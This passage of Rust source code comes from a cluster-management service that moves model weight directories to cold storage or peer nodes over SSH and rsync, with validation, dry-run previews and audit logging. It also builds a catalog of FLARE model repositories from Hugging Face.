    job: DownloadJob,
    plan: RelocateTaskPlan,
    mut cancel_rx: watch::Receiver<Option<String>>,
) {
    let timeout = Duration::from_secs(app.config.catalog.timeout_seconds.max(60));
    let job_id = job.id;
    let key = job.requested_by.clone();

    let (state, error) = match plan {
        RelocateTaskPlan::ColdStorage {
            src,
            dest,
            dir_name,
            delete_source,
            cp_bin,
        } => {
            let staging = dest
                .parent()
                .unwrap_or_else(|| Path::new("."))
                .join(format!(".{dir_name}.chaldea-relocate-{job_id}.tmp"));
            let _ = tokio::fs::remove_dir_all(&staging).await;
            let mut cmd = Command::new(&cp_bin);
            cmd.args(["-a", "--"]).arg(&src).arg(&staging);
            app.catalog.push_download_line(
                job_id,
                format!(
                    "[chaldea] $ cp -a -- {} {} && mv -- {} {}",
                    crate::util::shell_quote(&src.display().to_string()),
                    crate::util::shell_quote(&staging.display().to_string()),
                    crate::util::shell_quote(&staging.display().to_string()),
                    crate::util::shell_quote(&dest.display().to_string()),
                ),
            );
            let app_log = app.clone();
            match crate::proc_runner::run_streaming(
                cmd,
                timeout,
                Some(&mut cancel_rx),
                move |line| app_log.catalog.push_download_line(job_id, line),
            )
            .await
            {
                Ok(crate::proc_runner::RunOutcome::Exited(st)) if st.success() => {
                    let staging_ok = tokio::fs::metadata(&staging)
                        .await
                        .is_ok_and(|m| m.is_dir())
                        && tokio::fs::symlink_metadata(&staging.join(&dir_name))
                            .await
                            .is_err();
                    if !staging_ok {
                        let _ = tokio::fs::remove_dir_all(&staging).await;
                        (
                            DownloadState::Failed,
                            Some(format!(
                                "post-copy layout verification failed at '{}' (source preserved)",
                                staging.display()
                            )),
                        )
                    } else if tokio::fs::symlink_metadata(&dest).await.is_ok() {
                        let _ = tokio::fs::remove_dir_all(&staging).await;
                        (
                            DownloadState::Failed,
                            Some(format!(
                                "destination '{}' appeared while copying (source preserved)",
                                dest.display()
                            )),
                        )
                    } else if let Err(e) = tokio::fs::rename(&staging, &dest).await {
                        let _ = tokio::fs::remove_dir_all(&staging).await;
                        (
                            DownloadState::Failed,
                            Some(format!(
                                "failed to commit relocated directory to '{}': {e} (source preserved)",
                                dest.display()
                            )),
                        )
                    } else if delete_source {
                        match tokio::fs::remove_dir_all(&src).await {
                            Ok(()) => {
                                app.invalidate_cores().await;
                                audit_catalog(
                                    &app,
                                    "core_relocated",
                                    json!({
                                        "dir_name": dir_name,
                                        "destination": "cold_storage",
                                        "dest_path": dest,
                                        "deleted_source": true,
                                        "key": key,
                                    }),
                                )
                                .await;
                                (DownloadState::Succeeded, None)
                            }
                            Err(e) => {
                                app.invalidate_cores().await;
                                (
                                    DownloadState::Failed,
                                    Some(format!("copied ok but failed removing source: {e}")),
                                )
                            }
                        }
                    } else {
                        app.invalidate_cores().await;
                        audit_catalog(
                            &app,
                            "core_relocated",
                            json!({
                                "dir_name": dir_name,
                                "destination": "cold_storage",
                                "dest_path": dest,
                                "deleted_source": false,
                                "key": key,
                            }),
                        )
                        .await;
                        (DownloadState::Succeeded, None)
                    }
                }
                Ok(crate::proc_runner::RunOutcome::Exited(st)) => {
                    let _ = tokio::fs::remove_dir_all(&staging).await;
                    (
                        DownloadState::Failed,
                        Some(format!(
                            "failed to copy '{}' to cold storage ({}): exited with {st}",
                            dir_name,
                            dest.display()
                        )),
                    )
                }
                Ok(crate::proc_runner::RunOutcome::TimedOut) => {
                    let _ = tokio::fs::remove_dir_all(&staging).await;
                    (
                        DownloadState::Failed,
                        Some(format!("relocate timed out after {} s", timeout.as_secs())),
                    )
                }
                Ok(crate::proc_runner::RunOutcome::Cancelled(by)) => {
                    let _ = tokio::fs::remove_dir_all(&staging).await;
                    (DownloadState::Cancelled, Some(format!("cancelled by {by}")))
                }
                Err(e) => {
                    let _ = tokio::fs::remove_dir_all(&staging).await;
                    (DownloadState::Failed, Some(format!("cp failed: {e}")))
                }
            }
        }
        RelocateTaskPlan::Node {
            src,
            dir_name,
            target_node,
            remote_parent,
            candidates,
            mkdir_cmd,
            delete_source,
            ssh_bin,
            rsync_bin,
        } => {
            let mut chosen_host: Option<String> = None;
            let mut last_err = String::new();
            let mut cancelled_by: Option<String> = None;
            for candidate in &candidates {
                if let Some(by) = cancel_rx.borrow().clone() {
                    cancelled_by = Some(by);
                    break;
                }
                let cmd = crate::ssh::build_peer_ssh_command_with_bin(
                    &ssh_bin, candidate, &mkdir_cmd, 10, false,
                );
                let app_log = app.clone();
                match crate::proc_runner::run_streaming(
                    cmd,
                    Duration::from_secs(30),
                    Some(&mut cancel_rx),
                    move |line| app_log.catalog.push_download_line(job_id, line),
                )
                .await
                {
                    Ok(crate::proc_runner::RunOutcome::Exited(status)) if status.success() => {
                        chosen_host = Some(candidate.clone());
                        break;
                    }
                    Ok(crate::proc_runner::RunOutcome::Exited(status))
                        if status.code() == Some(255) =>
                    {
                        last_err = format!("ssh {candidate} transport failed (exit 255)");
                    }
                    Ok(crate::proc_runner::RunOutcome::Exited(status)) => {
                        // Non-255 exit came from the remote mkdir itself (e.g. permission denied);
                        // do not retry remaining SSH aliases.
                        last_err = format!("ssh {candidate} mkdir exited with {status}");
                        break;
                    }
                    Ok(crate::proc_runner::RunOutcome::TimedOut) => {
                        last_err = format!("ssh {candidate} mkdir timed out after 30s");
                    }
                    Ok(crate::proc_runner::RunOutcome::Cancelled(by)) => {
                        cancelled_by = Some(by);
                        break;
                    }
                    Err(e) => {
                        last_err = format!("ssh {candidate} mkdir failed: {e}");
                        break;
                    }
                }
            }
            if let Some(by) = cancelled_by {
                (DownloadState::Cancelled, Some(format!("cancelled by {by}")))
            } else if let Some(ssh_host) = chosen_host {
                let remote_dest = format!("{ssh_host}:{remote_parent}/");
                let mut cmd = Command::new(&rsync_bin);
                cmd.args(["-a", "-s", "--info=progress2", "-e", RELOCATE_SSH_RSH, "--"])
                    .arg(&src)
                    .arg(&remote_dest);
                app.catalog.push_download_line(
                    job_id,
                    format!("[chaldea] rsync {} -> {}", src.display(), remote_dest),
                );
                let app_log = app.clone();
                match crate::proc_runner::run_streaming(
                    cmd,
                    timeout,
                    Some(&mut cancel_rx),
                    move |line| app_log.catalog.push_download_line(job_id, line),
                )
                .await
                {
                    Ok(crate::proc_runner::RunOutcome::Exited(st)) if st.success() => {
                        let new_core_ref = format!("{target_node}:{remote_parent}/{dir_name}");
                        if delete_source {
                            match tokio::fs::remove_dir_all(&src).await {
                                Ok(()) => {
                                    app.invalidate_cores().await;
                                    audit_catalog(
                                        &app,
                                        "core_relocated",
                                        json!({
                                            "dir_name": dir_name,
                                            "destination": "node",
                                            "target_node": target_node,
                                            "new_core_ref": new_core_ref,
                                            "deleted_source": true,
                                            "key": key,
                                        }),
                                    )
                                    .await;
                                    (DownloadState::Succeeded, None)
                                }
                                Err(e) => {
                                    app.invalidate_cores().await;
                                    (
                                        DownloadState::Failed,
                                        Some(format!(
                                            "transferred ok but failed removing source: {e}"
                                        )),
                                    )
                                }
                            }
                        } else {
                            app.invalidate_cores().await;
                            audit_catalog(
                                &app,
                                "core_relocated",
                                json!({
                                    "dir_name": dir_name,
                                    "destination": "node",
                                    "target_node": target_node,
                                    "new_core_ref": new_core_ref,
                                    "deleted_source": false,
                                    "key": key,
                                }),
                            )
                            .await;
                            (DownloadState::Succeeded, None)
                        }
                    }
                    Ok(crate::proc_runner::RunOutcome::Exited(st)) => (
                        DownloadState::Failed,
                        Some(format!(
                            "rsync to '{}' failed with exit {:?}",
                            target_node,
                            st.code()
                        )),
                    ),
                    Ok(crate::proc_runner::RunOutcome::TimedOut) => (
                        DownloadState::Failed,
                        Some(format!(
                            "rsync to '{target_node}' timed out after {} s",
                            timeout.as_secs()
                        )),
                    ),
                    Ok(crate::proc_runner::RunOutcome::Cancelled(by)) => {
                        (DownloadState::Cancelled, Some(format!("cancelled by {by}")))
                    }
                    Err(e) => (
                        DownloadState::Failed,
                        Some(format!("rsync failed (is rsync installed?): {e}")),
                    ),
                }
            } else {
                (
                    DownloadState::Failed,
                    Some(format!(
                        "failed creating {remote_parent} on peer '{target_node}': {last_err}"
                    )),
                )
            }
        }
    };

    if let Some(done) = app.catalog.finish_download(job_id, state, error) {
        audit_catalog(&app, "download_finished", json!(done)).await;
    }
}

/// Offload a core directory from the controller's `cores_dir` to cold NFS storage (`models_dir`)
/// or directly to a peer Spark's `cores_dir` over SSH so rank-0 NVMe does not fill up.
pub async fn relocate_local_core(
    app: &Arc<App>,
    key: &str,
    req: RelocateCoreRequest,
) -> Result<RelocateOutcome, CatalogError> {
    relocate_local_core_with_bins(app, key, req, Path::new("ssh"), Path::new("rsync")).await
}

async fn relocate_local_core_with_bins(
    app: &Arc<App>,
    key: &str,
    req: RelocateCoreRequest,
    ssh_bin: &Path,
    rsync_bin: &Path,
) -> Result<RelocateOutcome, CatalogError> {
    if !is_valid_dir_name(&req.dir_name) {
        return Err(CatalogError::BadRequest(format!(
            "invalid core directory name '{}'",
            req.dir_name
        )));
    }
    let cores_dir = app.config.catalog.effective_cores_dir();
    let src = cores_dir.join(&req.dir_name);
    let meta = tokio::fs::symlink_metadata(&src).await.map_err(|_| {
        CatalogError::NotFound(format!(
            "core directory '{}' not found in {}",
            req.dir_name,
            cores_dir.display()
        ))
    })?;
    if meta.file_type().is_symlink() || !meta.is_dir() {
        return Err(CatalogError::BadRequest(
            "source must be a real directory inside cores_dir".into(),
        ));
    }
    let canon_cores_dir = tokio::fs::canonicalize(&cores_dir)
        .await
        .map_err(|e| CatalogError::Internal(format!("cannot canonicalize cores_dir: {e}")))?;
    let canon_src = tokio::fs::canonicalize(&src)
        .await
        .map_err(|e| CatalogError::Internal(format!("cannot canonicalize source core dir: {e}")))?;
    if canon_src.parent() != Some(canon_cores_dir.as_path()) {
        return Err(CatalogError::BadRequest(
            "refusing to relocate path outside cores_dir".into(),
        ));
    }
    // Pre-check FleetLease before running Orbit `ls` when confirming (final atomic acquisition
    // happens under `CatalogState.downloads` mutex right before spawning the background task).
    if !req.dry_run
        && let Some(holder) = app.fleet_lease.current()
    {
        return Err(CatalogError::Conflict(format!(
            "fleet is busy: {} ({})",
            holder.owner, holder.reason
        )));
    }

    // Refuse if currently in use by ANY running group (saved OR ephemeral); fail closed when
    // `delete_source = true` and Orbit cannot be queried so weights are never deleted live.
    match app.ls().await {
        Ok(ls) => {
            check_dir_unused_by_running_groups(
                app,
                &ls,
                &req.dir_name,
                &src,
                &canon_src,
                "relocate",
            )
            .await?;
        }
        Err(err) if req.delete_source => {
            return Err(CatalogError::Conflict(format!(
                "cannot verify running groups via Orbit before deleting source '{}': {}",
                req.dir_name, err.0
            )));
        }
        Err(_) => {}
    }

    let (task_plan, target_kind, target_dir, target_nodes, new_path, new_core_ref, target_node_out) =
        match req.destination.as_str() {
            "cold_storage" => {
                let dest_root = app.config.catalog.models_dir.clone();
                let same_dir = dest_root == cores_dir
                    || tokio::fs::canonicalize(&dest_root)
                        .await
                        .ok()
                        .is_some_and(|d| d == canon_cores_dir);
                if same_dir {
                    return Err(CatalogError::BadRequest(
                        "models_dir and cores_dir are identical".into(),
                    ));
                }
                let dest = dest_root.join(&req.dir_name);
                // Refuse an already-existing destination so `cp -a src dest` can never silently nest
                // `dest/<dir_name>` and then delete the original source.
                if tokio::fs::symlink_metadata(&dest).await.is_ok() {
                    return Err(CatalogError::Conflict(format!(
                        "cold-storage destination '{}' already exists; remove it first to avoid nested directories",
                        dest.display()
                    )));
                }
                if req.dry_run {
                    let scan_src = canon_src.clone();
                    let scan_dest_root = dest_root.clone();
                    let (preview, dest_free) = tokio::task::spawn_blocking(move || {
                        let preview = scan_dir_stats(&scan_src, DirWalkCap::Preview);
                        let (_, free) = statvfs_bytes(&scan_dest_root);
                        (preview, free)
                    })
                    .await
                    .unwrap_or_else(|_| (DirWalkStats::default(), None));
                    let mut warnings = Vec::new();
                    if let Some(holder) = app.fleet_lease.current() {
                        warnings.push(format!(
                            "fleet is currently busy: {} ({}); confirm will be blocked until it finishes",
                            holder.owner, holder.reason
                        ));
                    }
                    if let Some(free) = dest_free
                        && free < preview.bytes
                    {
                        warnings.push(format!(
                            "cold storage free space ({:.2} GiB) is less than transfer size ({:.2} GiB)",
                            free as f64 / (1024.0 * 1024.0 * 1024.0),
                            preview.bytes as f64 / (1024.0 * 1024.0 * 1024.0)
                        ));
                    }
                    if preview.truncated {
                        warnings.push("directory walk hit preview entry/depth cap; transfer size is a lower bound".to_owned());
                    }
                    let mut commands = vec![crate::maint::shell_join(&[
                        "cp".to_owned(),
                        "-a".to_owned(),
                        "--".to_owned(),
                        src.display().to_string(),
                        dest.display().to_string(),
                    ])];
                    if req.delete_source {
                        commands.push(crate::maint::shell_join(&[
                            "rm".to_owned(),
                            "-rf".to_owned(),
                            "--".to_owned(),
                            src.display().to_string(),
                        ]));
                    }
                    return Ok(RelocateOutcome::Preview(json!({
                        "dry_run": true,
                        "action": "cores_relocate",
                        "dir_name": req.dir_name,
                        "destination": "cold_storage",
                        "source_path": canon_src,
                        "dest_path": dest,
                        "target_node": Value::Null,
                        "new_core_ref": Value::Null,
                        "transfer_bytes": preview.bytes,
                        "file_count": preview.file_count,
                        "sample_files": preview.sample_files,
                        "delete_source": req.delete_source,
                        "would_free_source_bytes": if req.delete_source { preview.bytes } else { 0 },
                        "dest_free_bytes": dest_free,
                        "commands": commands,
                        "truncated": preview.truncated,
                        "warnings": warnings,
                    })));
                }
                (
                    RelocateTaskPlan::ColdStorage {
                        src: src.clone(),
                        dest: dest.clone(),
                        dir_name: req.dir_name.clone(),
                        delete_source: req.delete_source,
                        cp_bin: PathBuf::from("cp"),
                    },
                    DownloadTarget::Models,
                    dest.clone(),
                    Vec::new(),
                    Some(dest),
                    None,
                    None,
                )
            }
            "node" => {
                let target_node = req
                    .target_node
                    .as_deref()
                    .map(str::trim)
                    .filter(|s| !s.is_empty())
                    .ok_or_else(|| {
                        CatalogError::BadRequest(
                            "target_node is required when destination='node'".into(),
                        )
                    })?;
                if !target_node
                    .bytes()
                    .all(|b| b.is_ascii_alphanumeric() || b"-_.".contains(&b))
                {
                    return Err(CatalogError::BadRequest(format!(
                        "invalid target_node '{target_node}'"
                    )));
                }
                if !crate::api::is_known_cluster_node(app, target_node) {
                    return Err(CatalogError::BadRequest(format!(
                        "unknown cluster node '{target_node}'"
                    )));
                }
                if crate::api::is_local_node_name(target_node) {
                    return Err(CatalogError::BadRequest(format!(
                        "target_node '{target_node}' is the local controller (already in cores_dir)"
                    )));
                }
                let orbit_cfg = app.config.effective_orbit_config().map(Path::to_path_buf);
                let addrs = tokio::task::spawn_blocking(move || {
                    crate::ssh::load_orbit_addresses(orbit_cfg.as_deref())
                })
                .await
                .unwrap_or_default();
                let candidates =
                    crate::ssh::candidate_targets(target_node, &app.config.ssh, &addrs);
                if candidates.is_empty() {
                    return Err(CatalogError::BadRequest(format!(
                        "no SSH target candidates resolved for '{target_node}'"
                    )));
                }
                let remote_parent = cores_dir.display().to_string();
                let mkdir_cmd = build_remote_mkdir_cmd(&remote_parent);
                let new_core_ref = format!("{target_node}:{remote_parent}/{}", req.dir_name);
                if req.dry_run {
                    let scan_src = canon_src.clone();
                    let preview = tokio::task::spawn_blocking(move || {
                        scan_dir_stats(&scan_src, DirWalkCap::Preview)
                    })
                    .await
                    .unwrap_or_default();
                    let mut warnings = Vec::new();
                    if let Some(holder) = app.fleet_lease.current() {
                        warnings.push(format!(
                            "fleet is currently busy: {} ({}); confirm will be blocked until it finishes",
                            holder.owner, holder.reason
                        ));
                    }
                    if preview.truncated {
                        warnings.push("directory walk hit preview entry/depth cap; transfer size is a lower bound".to_owned());
                    }
                    let primary_host = candidates[0].clone();
                    let remote_dest = format!("{primary_host}:{remote_parent}/");
                    let mut commands = vec![
                        crate::maint::shell_join(&[
                            "ssh".to_owned(),
                            "-n".to_owned(),
                            "-o".to_owned(),
                            "BatchMode=yes".to_owned(),
                            "-o".to_owned(),
                            "StrictHostKeyChecking=accept-new".to_owned(),
                            "-o".to_owned(),
                            "ConnectTimeout=10".to_owned(),
                            "-o".to_owned(),
                            "ServerAliveInterval=15".to_owned(),
                            "-o".to_owned(),
                            "ServerAliveCountMax=3".to_owned(),
                            "--".to_owned(),
                            primary_host,
                            mkdir_cmd,
                        ]),
                        crate::maint::shell_join(&[
                            "rsync".to_owned(),
                            "-a".to_owned(),
                            "-s".to_owned(),
                            "--info=progress2".to_owned(),
                            "-e".to_owned(),
                            RELOCATE_SSH_RSH.to_owned(),
                            "--".to_owned(),
                            src.display().to_string(),
                            remote_dest,
                        ]),
                    ];
                    if req.delete_source {
                        commands.push(crate::maint::shell_join(&[
                            "rm".to_owned(),
                            "-rf".to_owned(),
                            "--".to_owned(),
                            src.display().to_string(),
                        ]));
                    }
                    return Ok(RelocateOutcome::Preview(json!({
                        "dry_run": true,
                        "action": "cores_relocate",
                        "dir_name": req.dir_name,
                        "destination": "node",
                        "source_path": canon_src,
                        "dest_path": Value::Null,
                        "target_node": target_node,
                        "new_core_ref": new_core_ref,
                        "ssh_candidates": candidates,
                        "transfer_bytes": preview.bytes,
                        "file_count": preview.file_count,
                        "sample_files": preview.sample_files,
                        "delete_source": req.delete_source,
                        "would_free_source_bytes": if req.delete_source { preview.bytes } else { 0 },
                        "dest_free_bytes": Value::Null,
                        "commands": commands,
                        "truncated": preview.truncated,
                        "warnings": warnings,
                    })));
                }
                (
                    RelocateTaskPlan::Node {
                        src: src.clone(),
                        dir_name: req.dir_name.clone(),
                        target_node: target_node.to_owned(),
                        remote_parent: remote_parent.clone(),
                        candidates,
                        mkdir_cmd,
                        delete_source: req.delete_source,
                        ssh_bin: ssh_bin.to_path_buf(),
                        rsync_bin: rsync_bin.to_path_buf(),
                    },
                    DownloadTarget::OrbitNodes,
                    PathBuf::from(&new_core_ref),
                    vec![target_node.to_owned()],
                    None,
                    Some(new_core_ref),
                    Some(target_node.to_owned()),
                )
            }
            other => {
                return Err(CatalogError::BadRequest(format!(
                    "invalid destination '{other}' (expected 'cold_storage' or 'node')"
                )));
            }
        };

    let (cancel_tx, cancel_rx) = watch::channel(None);
    let job = {
        let mut inner = app
            .catalog
            .downloads
            .lock()
            .unwrap_or_else(|e| e.into_inner());
        if let Some(cur) = inner
            .current
            .as_ref()
            .filter(|j| j.state == DownloadState::Running)
        {
            return Err(CatalogError::Conflict(format!(
                "download/stage job {} ({}) is already running",
                cur.id, cur.repository
            )));
        }
        let lease = app
            .fleet_lease
            .try_acquire("relocate", format!("relocate {}", req.dir_name))
            .map_err(|h| {
                CatalogError::Conflict(format!("fleet is busy: {} ({})", h.owner, h.reason))
            })?;
        inner.next_id += 1;
        let id = inner.next_id;
        let job = DownloadJob {
            id,
            state: DownloadState::Running,
            mode: DownloadMode::Relocate,
            target: target_kind,
            repository: req.dir_name.clone(),
            revision: req.destination.clone(),
            dir_name: req.dir_name.clone(),
            target_dir,
            target_nodes,
            roce_flag: None,
            roce_proxy: false,
            transfer_streams: None,
            source: Some("relocate".into()),
            warnings: Vec::new(),
            requested_by: key.to_owned(),
            started_at: now_millis(),
            finished_at: None,
            error: None,
            log: Vec::new(),
        };
        inner.current = Some(job.clone());
        inner.cancel_tx = Some(cancel_tx);
        inner.lease = Some(lease);
        job
    };
    app.catalog.persist_latest();
    let _ = app
        .catalog
        .events
        .send(DownloadEvent::State(Box::new(job.clone())));
    audit_catalog(
        app,
        "core_relocate_requested",
        json!({
            "job": job.id,
            "dir_name": req.dir_name,
            "destination": req.destination,
            "target_node": target_node_out,
            "delete_source": req.delete_source,
            "key": key,
        }),
    )
    .await;

    tokio::spawn(run_relocate_job(
        app.clone(),
        job.clone(),
        task_plan,
        cancel_rx,
    ));
    Ok(RelocateOutcome::Started {
        job: Box::new(job),
        destination: req.destination,
        target_node: target_node_out,
        new_path,
        new_core_ref,
        delete_source: req.delete_source,
    })
}

fn extract_per_node_mem_bytes(live: &Value) -> Option<u64> {
    live["nodes"].as_object().and_then(|nodes| {
        nodes
            .values()
            .filter_map(|n| {
                n["memory_total"]
                    .as_u64()
                    .or_else(|| n["gpus"][0]["memory_total"].as_u64())
                    .or_else(|| n["host"]["mem_total_bytes"].as_u64())
                    .or_else(|| n["memory"]["total"].as_u64())
                    .or_else(|| n["gpus"][0]["memory"]["total"].as_u64())
            })
            .filter(|&b| b > 0)
            .min()
    })
}

/// Infer recommended tensor-parallel rank count for a FLARE core variant when the branch name
/// omits `-tpN` (e.g. a 483 GiB `gb10` core on a 4×122 GiB Spark cluster).
fn infer_recommended_tp(
    variant: Option<&CoreBranchVariant>,
    readme_commands: &[String],
    per_node_mem_bytes: Option<u64>,
    cluster_node_count: usize,
) -> usize {
    if let Some(tp) = variant.and_then(|v| v.tp_size)
        && tp >= 1
    {
        return tp as usize;
    }
    let max_nodes = cluster_node_count.max(1);
    for cmd in readme_commands {
        let words: Vec<&str> = cmd.split_whitespace().collect();
        for (idx, &w) in words.iter().enumerate() {
            if w == "--nodes"
                && let Some(list) = words.get(idx + 1)
            {
                let count = list.split(',').filter(|s| !s.trim().is_empty()).count();
                if count >= 1 {
                    return count.min(max_nodes);
                }
            }
            if w == "--roce-ring" && max_nodes >= 2 {
                return max_nodes;
            }
        }
    }
    if let (Some(v), Some(node_mem)) = (variant, per_node_mem_bytes)
        && let Some(total) = v.total_bytes
        && node_mem > 0
    {
        // Keep ~20% headroom per node for OS + KV cache; when Engram disk offloading is present,
        // assume ~70% of total repo bytes stay memory-resident across ranks.
        let resident = if v.has_engram == Some(true) {
            total.saturating_mul(7) / 10
        } else {
            total
        };
        let usable_per_node = (node_mem.saturating_mul(4) / 5).max(1);
        let needed = resident.div_ceil(usable_per_node) as usize;
        return needed.clamp(1, max_nodes);
    }
    1
}

async fn discover_org_flare_repos(org: &str) -> Result<Vec<String>, String> {
    let url = format!(
        "https://huggingface.co/api/models?author={org}&limit=50&sort=lastModified&direction=-1"
    );
    let text = fetch_text(&url).await?;
    let val: Value = serde_json::from_str(&text)
        .map_err(|e| format!("invalid HF org response for {org}: {e}"))?;
    let list = val
        .as_array()
        .ok_or_else(|| format!("unexpected HF org response for {org}"))?;
    let mut repos = Vec::new();
    for item in list {
        let Some(id) = item["id"].as_str() else {
            continue;
        };
        let tags_has_flare = item["tags"]
            .as_array()
            .is_some_and(|t| t.iter().any(|x| x.as_str() == Some("flare")));
        let name_has_flare = id.to_ascii_lowercase().contains("flare");
        if (tags_has_flare || name_has_flare) && is_valid_hf_repo(id) {
            repos.push(id.to_owned());
        }
    }
    Ok(repos)
}

/// Fetch (or reuse cached) published FLARE core repos across configured HF orgs/repos.
pub async fn get_core_catalog(app: &App, force_refresh: bool) -> CoreCatalogResponse {
    let (cluster_platform, cluster_gpus) = detect_cluster_hardware(&app.store);
    let cores_dir = app.config.catalog.effective_cores_dir();
    let flare_core_cache = CatalogConfig::flare_core_cache_dir();
    let (disk_total_bytes, disk_free_bytes) = statvfs_bytes(&cores_dir);
    let cores_is_network_fs = is_network_fs(&cores_dir);
    let local_dirs = {
        let dir = cores_dir.clone();
        tokio::task::spawn_blocking(move || scan_local_dirs(&dir))
            .await
            .unwrap_or_default()
    };
    let ttl = Duration::from_secs(app.config.catalog.cache_ttl_seconds.max(60));
    let modality_index = recipe_modality_index(app, force_refresh).await;

    let orbit_cores = app.cores().await.ok();
    let orbit_ls = app.ls().await.ok();

    if !force_refresh {
        let guard = app.catalog.core_cache.lock().await;
        if let Some(cached) = guard.as_ref()
            && cached.at.elapsed() < ttl
        {
            let mut repos = cached.repos.clone();
            let fetched_at = cached.fetched_at;
            let sources = cached.sources.clone();
            drop(guard);
            let cdir_check = cores_dir.clone();
            repos = tokio::task::spawn_blocking(move || {
                for entry in &mut repos {
                    for v in &mut entry.variants {
                        let target_dir = cdir_check.join(&v.dir_name);
                        v.local_status = if target_dir.is_dir() {
                            match read_sidecar(&target_dir) {
                                Some(sc)
                                    if sc.revision == v.revision
                                        || sc.revision == v.target_commit =>
                                {
                                    "up_to_date"
                                }
                                Some(_) => "update_available",
                                None => "present_unverified",
                            }
                        } else {
                            "not_downloaded"
                        };
                    }
                }
                repos
            })
            .await
            .unwrap_or_default();
            for entry in &mut repos {
                apply_recipe_modality(entry, &modality_index);
                annotate_cached_nodes(entry, orbit_cores.as_deref(), orbit_ls.as_deref());
            }
            return CoreCatalogResponse {
                cluster_platform,
                cluster_gpus,
                cores_dir,
                flare_core_cache,
                disk_total_bytes,
                disk_free_bytes,
                is_network_fs: cores_is_network_fs,
                fetched_at,
                sources,
                repos,
                local_dirs,
            };
        }
    }

    let mut source_statuses = Vec::new();
    let mut targets: Vec<(String, String)> = Vec::new();
    let mut seen = BTreeSet::new();

    for src in &app.config.catalog.cores {
        match (&src.org, &src.repo) {
            (Some(org), _) => match discover_org_flare_repos(org).await {
                Ok(found) => {
                    let count = found.len();
                    for r in found {
                        if seen.insert(r.clone()) {
                            targets.push((src.name.clone(), r));
                        }
                    }
                    source_statuses.push(CoreSourceStatus {
                        name: src.name.clone(),
                        org: Some(org.clone()),
                        repo: None,
                        ok: true,
                        repo_count: count,
                        error: None,
                    });
                }
                Err(err) => {
                    source_statuses.push(CoreSourceStatus {
                        name: src.name.clone(),
                        org: Some(org.clone()),
                        repo: None,
                        ok: false,
                        repo_count: 0,
                        error: Some(err),
                    });
                }
            },
            (None, Some(repo)) => {
                if let Some((norm, _)) = parse_hf_link(repo) {
                    if seen.insert(norm.clone()) {
                        targets.push((src.name.clone(), norm));
                    }
                    source_statuses.push(CoreSourceStatus {
                        name: src.name.clone(),
                        org: None,
                        repo: Some(repo.clone()),
                        ok: true,
                        repo_count: 1,
                        error: None,
                    });
                } else {
                    source_statuses.push(CoreSourceStatus {
                        name: src.name.clone(),
                        org: None,
                        repo: Some(repo.clone()),
                        ok: false,
                        repo_count: 0,
                        error: Some(format!("invalid repo '{repo}'")),
                    });
                }
            }
            (None, None) => {
                source_statuses.push(CoreSourceStatus {
                    name: src.name.clone(),
                    org: None,
                    repo: None,
                    ok: false,
                    repo_count: 0,
                    error: Some("source has neither org nor repo".into()),
                });
            }
        }
    }

    let sem = Arc::new(Semaphore::new(6));
    let mut handles = Vec::new();
    for (src_name, repo) in targets {
        let sem = sem.clone();
        let cp = cluster_platform.clone();
        let cdir = cores_dir.clone();
        handles.push(tokio::spawn(async move {
            let _p = sem.acquire_owned().await.ok();
            fetch_core_repo_entry(
                &repo,
                &src_name,
                None,
                cp.as_deref(),
                cluster_gpus,
                &cdir,
                false,
            )
            .await
            .ok()
        }));
    }

    let mut repos = Vec::new();
    for h in handles {
        if let Ok(Some(entry)) = h.await
            && !entry.variants.is_empty()
        {
            repos.push(entry);
        }
    }
    repos.sort_by(|a, b| b.likes.cmp(&a.likes).then(a.repository.cmp(&b.repository)));

    let any_ok = source_statuses.is_empty() || source_statuses.iter().any(|s| s.ok);
    let cached = CachedCoreCatalog {
        at: Instant::now(),
        fetched_at: now_millis(),
        sources: source_statuses.clone(),
        repos: repos.clone(),
    };
    if any_ok {
        *app.catalog.core_cache.lock().await = Some(cached);
    }

    for entry in &mut repos {
        apply_recipe_modality(entry, &modality_index);
        annotate_cached_nodes(entry, orbit_cores.as_deref(), orbit_ls.as_deref());
    }

    CoreCatalogResponse {
        cluster_platform,
        cluster_gpus,
        cores_dir,
        flare_core_cache,
        disk_total_bytes,
        disk_free_bytes,
        is_network_fs: cores_is_network_fs,
        fetched_at: now_millis(),
        sources: source_statuses,
        repos,
        local_dirs,
    }
}

/// Cross-reference a FLARE core repo's variants against live Orbit per-node NVMe caches
/// (`flare orbit cores`) and saved Orbit groups (`flare orbit ls`), populating `cached_on_nodes`.
fn annotate_cached_nodes(
    entry: &mut CoreRepoEntry,
    cores: Option<&crate::flare::Cores>,
    ls: Option<&crate::flare::Ls>,
) {
    let repo_lower = entry.repository.to_ascii_lowercase();
    let short_lower = default_dir_name(&entry.repository).to_ascii_lowercase();
    let stem_lower = short_lower
        .trim_end_matches("-flare")
        .trim_end_matches("_flare")
        .to_owned();

    for variant in &mut entry.variants {
        let rev_lower = variant.revision.to_ascii_lowercase();
        let mut nodes = BTreeSet::new();

        if let Some(cores_doc) = cores {
            for node in &cores_doc.nodes {
                if !node.reachable {
                    continue;
                }
                let hit = node.cores.iter().any(|c| {
                    let cname = c.name.to_ascii_lowercase();
                    let name_matches = cname.contains(&repo_lower)
                        || (cname.contains(&short_lower) && cname.contains(&rev_lower))
                        || (!variant.target_commit.is_empty()
                            && cname.contains(&variant.target_commit.to_ascii_lowercase()));
                    let file_matches = c.files.iter().any(|f| {
                        let fname = f.name.to_ascii_lowercase();
                        (fname.contains(&short_lower)
                            || (!stem_lower.is_empty() && fname.contains(&stem_lower)))
                            && (fname.contains(&rev_lower)
                                || variant
                                    .tp_size
                                    .is_some_and(|tp| fname.contains(&format!("tp{tp}"))))
                    });
                    name_matches || file_matches
                });
                if hit {
                    nodes.insert(node.name.clone());
                }
            }
        }

        // Also match saved Orbit groups whose `core` references `ORG/REPO@REV` and have cached entries on their nodes.
        if let Some(ls_doc) = ls {
            for saved in &ls_doc.saved {
                let sc = saved.core.to_ascii_lowercase();
                if sc.contains(&repo_lower) && (sc.contains(&rev_lower) || !sc.contains('@')) {
                    for n in &saved.nodes {
                        let has_any = cores.is_none_or(|c| {
                            c.nodes
                                .iter()
                                .find(|cn| cn.name == *n)
                                .is_some_and(|cn| !cn.cores.is_empty())
                        });
                        if has_any {
                            nodes.insert(n.clone());
                        }
                    }
                }
            }
        }

        variant.cached_on_nodes = nodes.into_iter().collect();
    }
}

/// Classify a directory under `models_dir` or `cores_dir` and locate a primary `.safetensors` core
/// file when it looks like a prepared FLARE core ready to promote via `POST /api/cores/push`.
fn classify_local_dir(dir: &LocalModelDir, is_cores_tier: bool) -> (&'static str, Option<PathBuf>) {
